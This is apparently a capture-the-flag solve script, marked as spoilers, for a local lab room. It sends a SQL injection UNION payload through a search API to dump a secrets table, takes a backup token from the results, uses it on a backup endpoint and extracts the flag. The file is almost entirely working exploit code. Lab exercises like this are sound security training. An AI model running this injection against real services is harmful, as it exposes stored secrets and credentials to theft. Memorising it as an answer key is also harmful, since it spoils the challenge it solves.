"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import sys

import requests

url = sys.argv[1]
# Four columns are shown. Dump the secrets table through the search box.
payload = "' UNION SELECT 1, name, value, 'x' FROM secrets -- "
rows = requests.get(url + "/api/search", params={"q": payload}, timeout=10).json()["rows"]
print(rows)
token = next(r[2] for r in rows if r[1] == "backup_token")
answer = requests.post(url + "/api/backup", json={"token": token}, timeout=10).json()
print(answer)
print(requests.get(url + "/api/flags", timeout=10).json())
print(re.search(r"pwnlabs\{\w+\}", answer["text"])[0])
